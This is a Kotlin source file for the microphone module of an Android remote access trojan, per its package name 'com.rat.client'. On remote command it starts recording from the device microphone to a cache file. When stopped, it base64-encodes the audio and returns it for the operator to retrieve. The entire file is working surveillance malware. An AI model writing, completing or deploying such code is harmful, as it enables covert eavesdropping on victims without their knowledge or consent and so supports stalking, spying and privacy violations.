package com.rat.client.module

import android.content.Context
import android.media.MediaRecorder
import android.util.Base64
import org.json.JSONObject
import java.io.File

class MicModule(private val ctx: Context) : Module {
    private var recorder: MediaRecorder? = null
    private var currentFile: File? = null

    override fun commands() = listOf("mic_start", "mic_stop")

    override suspend fun handle(cmd: String, args: JSONObject): JSONObject {
        return when (cmd) {
            "mic_start" -> {
                try {
                    val f = File(ctx.cacheDir, "rec_${System.currentTimeMillis()}.m4a")
                    currentFile = f
                    recorder = MediaRecorder().apply {
                        setAudioSource(MediaRecorder.AudioSource.MIC)
                        setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                        setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                        setOutputFile(f.absolutePath)
                        prepare()
                        start()
                    }
                    JSONObject().put("ok", true).put("msg", "recording started")
                } catch (e: Exception) {
                    JSONObject().put("ok", false).put("error", e.message ?: "mic error")
                }
            }
            "mic_stop" -> {
                try {
                    recorder?.stop()
                    recorder?.release()
                    recorder = null
                    val f = currentFile
                    if (f != null && f.exists()) {
                        val b64 = Base64.encodeToString(f.readBytes(), Base64.NO_WRAP)
                        currentFile = null
                        JSONObject().put("ok", true).put("name", f.name).put("data", b64)
                    } else {
                        JSONObject().put("ok", false).put("error", "no recording")
                    }
                } catch (e: Exception) {
                    JSONObject().put("ok", false).put("error", e.message ?: "stop error")
                }
            }
            else -> JSONObject().put("ok", false)
        }
    }
}
